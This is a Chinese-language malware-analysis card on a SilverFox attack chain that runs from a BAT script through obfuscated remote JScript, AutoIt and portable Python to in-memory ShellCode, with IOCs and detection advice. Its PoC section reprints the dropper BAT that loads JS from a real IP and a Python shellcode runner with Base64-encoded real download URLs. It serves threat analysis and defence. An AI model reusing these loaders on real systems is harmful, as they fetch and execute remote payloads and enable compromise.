---
id: code-analysis-reverse-windows-silverfox-bat-js-autoit-python-shellcode-chain
title: 银狐多语言脚本攻击链：BAT 生成 WSF + cscript 改名 js.exe 拉起 jsjiami 混淆 JS 多级解密 → AutoIt 口令 ZIP 解出便携 Python → qd.jpg 经 ctypes 内存执行 codemark ShellCode
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: silverfox-bat-js-autoit-python-shellcode-chain
tags:
- windows
- malware-analysis
- reverse
- silverfox
- bat
- wsf
- javascript
- jsjiami
- autoit
- portable-python
- ctypes
- shellcode
- c2
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1013
  verified_at: '2026-12-09T23:24:58+08:00'
  notes: 已逐张核对14张图：01 BAT（md C:\Users\Public\403、copy cscript.exe→js.exe、findstr zh-cn、ig://setlanguage、js.exe //nologo %~f0.wsf、WSF 加载 http://103.68.181.217/bat.js、Start-Process -Verb runAs、DeviceCredentialDeployment.exe）；02-06 jsjiami.com.v7 混淆与 MSXML2.XMLHTTP/ADODB.Stream 二级 JS；07/11 WScript.Shell、FolderExists/CopyFile/schtasks.exe、cmd /C DEL 自删；08 AutoIt rar -p code.zip + rand(10,30) FileAppend Wd1.ahk/qd.jpg + pythonw qd.jpg；09/10/12 execute_binary 线程、两条 Base64 解码为 vip7.org/shell/103.68.181.217.bin 与 svip8.org/svip.bin、VirtualAlloc 0x3000/0x04→VirtualProtect 0x40→memmove→CFUNCTYPE→VirtualFree 0x8000；14 codemark 特征。卡与截图一致；code.zip 口令明文/JS 解密算法/最终 ShellCode 原文未展开，卡边界已注明。dedup 与同族银狐卡（MSI+VBScript、EnumDesktopWindows、AutoIt FileInstall、搜狗侧加载）为不同样本链，独立成卡成立；5 个关联 wiki-link 均存在。无 CVE/版本。
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-silverfox-bat-js-autoit-python-shellcode-chain/
draft: false
kb_aliases:
- 银狐 BAT 攻击链
- BAT 自写 WSF
- cscript 改名 js.exe
- jsjiami.com.v7 恶意 JS
- AutoIt 口令 ZIP 释放便携 Python
- qd.jpg Python 加载器
- vip7.org/svip8.org ShellCode
- codemark ShellCode 内存执行
---

## 一句话结论

银狐黑产新攻击链用 BAT 作为入口：把 `cscript.exe` 复制成 `js.exe`、生成引用远程 `bat.js` 的 WSF 脚本文件，并以 PowerShell `Start-Process -Verb runAs` 重新拉起自身实现提权/执行；远程 JS 经 jsjiami.com.v7 字符串数组混淆，解密出下一级 JS 地址并下载执行，后续 JS 下载 `rar.exe`、带口令的 `code.zip` 与 AutoIt 脚本；AutoIt 用口令解压出便携 Python 运行时，随机串填充 `qd.jpg` 等文件后执行 `pythonw.exe qd.jpg`；Python 脚本解码 Base64 得到 `http://vip7.org/shell/103.68.181.217.bin`、`http://svip8.org/svip.bin` 两个 ShellCode 地址，线程化下载后用 ctypes `VirtualAlloc(PAGE_READWRITE)→VirtualProtect(RWX)→memmove→CFUNCTYPE` 在内存执行；ShellCode 带 `codemark` 特征，为已知银狐载荷，不重复分析。

## 原理

- **BAT 自改写为 WSF + cscript 代理执行**：初始 BAT 创建 `C:\Users\Public\403`，把系统 `cscript.exe` 复制为 `js.exe`，随后把一段新的批处理/WSF 内容重写回自身文件名（`> C:\Users\Public\403\%~nx0`）：其中 `<job><script type="text/javascript" src="http://103.68.181.217/bat.js"></script></job>` 让 Windows Script Host 从远程加载 JS，`js.exe //nologo "%~f0".wsf` 用改名的 cscript 执行；同时以 `powershell.exe Start-Process C:\Users\Public\403\%~nx0 -Verb runAs` 重新拉起生成的脚本请求管理员权限（配合安装/上线需要），并用 `findstr /i "zh-cn"` 与 `start ig://setlanguage?lang=classic-zh-cn` 做系统语言判断/切换浏览器语言。系统自带脚本宿主 + 改名系统程序让第一阶段不落地任何“恶意 exe”，降低静态检出。
- **jsjiami.com.v7 混淆的 JS 多级链**：下载到的 `bat.js` 由 jsjiami.com.v7 生成（字符串数组 + 旋转解密函数 + switch 分派 + `eval`），运行后经 `ActiveXObject("MSXML2.XMLHTTP")` 请求、`ADODB.Stream` 写文件，解密出下一级 JS 的 URL（`http://103.68.181.217/...`）并下载执行；调试器（DevTools）中可直接看到 `Microsoft.XMLHTTP`、`ADODB.Stream`、`WScript.Shell`、`Scripting.FileSystemObject` 等对象与解密后的 URL。第二级 JS 继续用同样手法解密、下载并生成后续文件，用 `WScript.Shell.Run`、`CopyFile`、`CreateFolder`/`FolderExists`、`schtasks.exe` 等落地与拉起（原文截图中可见 `C:\Users\Public\...`、`cmd /C DEL ...`、`schtasks.exe` 等字符串）。
- **AutoIt 口令 ZIP 释放便携 Python**：JS 下载恶意文件后在 `C:\Users\Public\403` 调用 AutoIt 脚本，核心行是 `RunWait, C:\Users\Public\403\rar.exe x -p%_pd% -y "C:\Users\Public\403\code.zip" "C:\Users\Public\403\Python\"`——用 `rar.exe` 和脚本内置口令解压 `code.zip` 得到完整便携 Python 运行时；随后生成 10–30 位 ASCII 随机串，`FileAppend` 到 `C:\Users\Public\403\Wd1.ahk` 与 `C:\Users\Public\403\Python\qd.jpg`（追加随机填充改变文件哈希、规避静态特征），最后 `%comspec% /c start C:\Users\Public\403\Python\pythonw.exe C:\Users\Public\403\Python\qd.jpg` 用自带解释器运行伪装成 jpg 的 Python 脚本。
- **qd.jpg Python 下载器 + ctypes 内存执行**：`qd.jpg` 先 `subprocess.Popen('cmd /C DEL ...qd.jpg')` 删除自身；`main()` 中硬编码两条 Base64 URL（解码为 `http://vip7.org/shell/103.68.181.217.bin` 与 `http://svip8.org/svip.bin`），为每条 URL 开 `threading.Thread(target=execute_binary, args=(url, delay, loop))`：`requests.get` 下载后若失败按 `delay` 重试，`loop=True` 时循环拉取；拿到 ShellCode 后 `kernel32.VirtualAlloc(None, size, 0x3000, 0x04)`（`MEM_COMMIT|MEM_RESERVE`、`PAGE_READWRITE`）→ `VirtualProtect(..., 0x40)`（`PAGE_EXECUTE_READWRITE`）→ `ctypes.memmove` 写入 → `ShellcodeFunction = ctypes.CFUNCTYPE(None)` 强转并调用，执行完 `VirtualFree(0x8000)`。
- **最终 ShellCode 复用**：内存中执行的 ShellCode 带 `codemark` 标记（hex 中可见 `codemark` 字符串与相关配置），即此前银狐组织的已知 ShellCode 载荷；原文明确不重复分析。整链的价值在于入口与中间层的多语言拼接：BAT（系统脚本）→ WSH/JScript（远程 JS）→ AutoIt（口令 ZIP + 随机填充）→ 便携 Python（Base64 多 C2 + 线程重试）→ 内存 ShellCode，每层都使用不同宿主，块与块之间只传递“下一个 URL/下一个脚本”，静态查杀难以沿链追踪。
- **为什么成立**：`cscript.exe`/`wscript.exe`/`cmd`/`powershell`/`pythonw` 都是系统或自带组件；WSF/JS/AutoIt/Python 脚本体积小、混淆后特征弱；远程加载让落盘文件不含真实载荷；口令 ZIP 与随机串追加让文件哈希不稳定；Python 的 ctypes 直接调用 Windows API 完成 RWX 内存与执行，无需编译 loader。

## 触发条件

- 受害者运行入口 BAT（钓鱼包、ZIP、快捷方式等投递）；系统 Windows Script Host 未被禁用。
- 主机可出网访问 `103.68.181.217` 与 `vip7.org`/`svip8.org` 等下载地址；`C:\Users\Public` 可写。
- 具备管理员权限或用户同意 UAC（`Start-Process -Verb runAs`）；`rar.exe`/便携 Python 运行时随包下载/解压成功。
- 安全软件未拦截 cscript/js.exe 远程脚本、AutoIt 解压执行与 Python 内存 RWX 执行。
- 分析侧：需要样本与隔离环境做脚本层逐级解密与动态调试。

## 利用步骤

（以下为逆向分析步骤，未执行样本）

1. 从入口 BAT 还原其自写内容：复制 `cscript.exe→js.exe`、WSF 模板（`<job><script src=.../bat.js`）、`Start-Process -Verb runAs`、语言判断与 `ig://` 协议调用；记录远程 JS URL `103.68.181.217/bat.js`。
2. 用 Node/浏览器 DevTools 或 jsjiami 解混淆脚本处理 `bat.js`：提取字符串数组、旋转/解密函数与 `eval` 参数，还原其下载的下一级 JS URL，并记录 MSXML2.XMLHTTP/ADODB.Stream/WScript.Shell/FileSystemObject 调用。
3. 逐级下载并解密后续 JS，提取其对 `rar.exe`、`code.zip`、AutoIt 脚本的下载/落盘/执行逻辑（`C:\Users\Public\403`、`schtasks.exe`、`cmd /C DEL` 等）。
4. 分析 AutoIt 脚本：读取 `rar.exe x -p<口令> -y code.zip Python\` 行拿解压口令，确认随机串 `FileAppend` 填充 `Wd1.ahk`/`qd.jpg` 的手法与 `pythonw.exe qd.jpg` 启动方式。
5. 解密 `qd.jpg`（Python 脚本）：解 Base64 得两个 ShellCode URL；确认线程下载重试/循环逻辑与 `VirtualAlloc(READWRITE)→VirtualProtect(RWX)→memmove→CFUNCTYPE` 执行链、自删除命令。
6. 隔离环境动态调试 Python 阶段（或静态提取下载物），在 `VirtualProtect/CFUNCTYPE` 调用点 dump 内存 ShellCode，确认 `codemark` 特征与银狐配置，按既有银狐载荷卡处理后续（不重复分析）。
7. 汇总 IOC：`103.68.181.217`、`vip7.org/shell/103.68.181.217.bin`、`svip8.org/svip.bin`、`C:\Users\Public\403` 目录族、`js.exe`/`code.zip`/`qd.jpg`/`Wd1.ahk` 文件、`rar.exe` 解压口令。

## PoC

入口 BAT 关键行为（按原文截图整理）：

```bat
md C:\Users\Public\403
copy C:\Windows\System32\cscript.exe C:\Users\Public\403\js.exe
(
  echo @echo off
  echo echo %~n0 ^| findstr /i "zh-cn" ^>nul
  echo if %errorlevel% equ 0 ^(
  echo   start ig://setlanguage?lang=classic-zh-cn
  echo ^)
  echo C:\Users\Public\403\js.exe //nologo "%%~f0".wsf
  echo del C:\Users\Public\403\%~nx0
  echo ---- Begin wsf script ----
  echo ^<job^>
  echo ^<script type="text/javascript" src="http://103.68.181.217/bat.js"^>^</script^>
  echo ^</job^>
) > C:\Users\Public\403\%~nx0
powershell.exe Start-Process C:\Users\Public\403\%~nx0 -Verb runAs
```

AutoIt 解压与启动（按原文截图整理）：

```autoit
RunWait, C:\Users\Public\403\rar.exe x -p%_pd% -y "C:\Users\Public\403\code.zip" "C:\Users\Public\403\Python\" , , Hide
; 生成 10-30 位随机串并 FileAppend 到 Wd1.ahk 与 Python\qd.jpg
RunWait, %comspec% /c start C:\Users\Public\403\Python\pythonw.exe C:\Users\Public\403\Python\qd.jpg , , Hide
```

Python 内存执行骨架（按原文截图整理）：

```python
import base64, ctypes, requests, threading, subprocess, time
encoded_urls = [("aHR0cDovL3ZpcDcub3JnL3NoZWxsLzEwMy42OC4xODEuMjE3LmJpbg==", 0, True),
                ("aHR0cDovL3N2aXA4Lm9yZy9zdmlwLmJpbg==", 60, False)]
ShellcodeFunction = ctypes.CFUNCTYPE(None)

def execute_shellcode(shellcode):
    size = len(shellcode)
    mem = ctypes.windll.kernel32.VirtualAlloc(None, size, 0x3000, 0x04)   # PAGE_READWRITE
    ctypes.windll.kernel32.VirtualProtect(mem, size, 0x40, ctypes.byref(ctypes.c_ulong()))
    ctypes.memmove(mem, shellcode, size)
    ShellcodeFunction(mem)()
```

说明：以上按原文截图重写为最小示意，未在本机执行；Base64 解码结果为 `http://vip7.org/shell/103.68.181.217.bin` 与 `http://svip8.org/svip.bin`；最终 ShellCode 为 codemark 银狐载荷，原文未重复分析。

## 变体与关联

- 变体：JS 混淆器可换其他家族（jsjiami v6/v7、obfuscator.io）；WSH 可换成 MSHTA/VBS；AutoIt 可换 NSIS/自解压包；便携 Python 可换其他运行时（Go/.NET 单文件）。
- 变体：口令 ZIP 与随机串填充用于改哈希/规避静态特征，口令与随机串长度可随机化；下载 URL 可继续用 Base64/异或隐藏，C2 可轮换多个域名与重试线程。
- 关联：`[[code-analysis-reverse-obfuscation-jsjiami-v6-string-array-switch-order-extraction]]`（jsjiami 字符串数组解混淆方法，本链为 v7 应用）；`[[code-analysis-reverse-windows-silverfox-autoit-fileinstall-libcef-webprocess-sideload]]`、`[[code-analysis-reverse-windows-silverfox-upx-http-txt-downloader-gh0st-memory]]`、`[[code-analysis-reverse-windows-silverfox-edge-xml-loader-mz-strip-jpg-shellcode]]`（同族其他银狐 Loader/投递链，最终载荷与配置解析相通）；`[[pentest-c2-python-loader-source-token-randomization-junk-padding]]`（Python 加载器与填充混淆的同类手法）。
- 边界：原文未给出 `code.zip` 口令明文、JS 各级解密算法细节与最终 ShellCode 分析（明确引用此前文章）；`DeviceCredentialDeployment.exe` 的具体提权机制在截图中未展开，卡内只按可见命令行描述。

## 检测与防御

- 检测：BAT 中出现 `copy cscript.exe`、生成 `js.exe`/`.wsf`、`<job><script src=...>`、`Start-Process -Verb runAs`、`findstr /i "zh-cn"`、`ig://setlanguage` 组合；`C:\Users\Public\403` 等 Public 子目录出现 `js.exe`、`rar.exe`、`code.zip`、`Python\`、`qd.jpg`、`Wd1.ahk`。
- 检测：`cscript.exe`/改名副本执行远程 JS（WSH 网络请求不是浏览器）；jsjiami 混淆特征（`jsjiami.com` 注释、字符串数组+eval）；AutoIt 进程调用 `rar.exe x -p...` 解压后立即 `pythonw.exe` 运行 `.jpg`。
- 检测：`pythonw.exe` 从 Public 目录运行 `.jpg` 脚本并调用 `VirtualAlloc/VirtualProtect(RWX)/ctypes`；进程外联 `vip7.org`/`svip8.org`/`103.68.181.217`；内存出现 `codemark` 银狐 ShellCode 特征。
- 防御：通过组策略/ASR 限制 Windows Script Host 与 cscript 执行来源；应用白名单禁止 Public 目录运行脚本宿主/rar/pythonw；监控 UAC 提升与 `Start-Process -Verb runAs`；出口拦截未知域名与对象路径；对 ZIP/BAT 投递做沙箱与内容检查。
- 响应：清理 `C:\Users\Public\403` 目录、计划任务与相关注册表；按银狐处置流程查杀内存 codemark 载荷；阻断 IOC 域名/IP 并对主机做哈希与 YARA 排查。
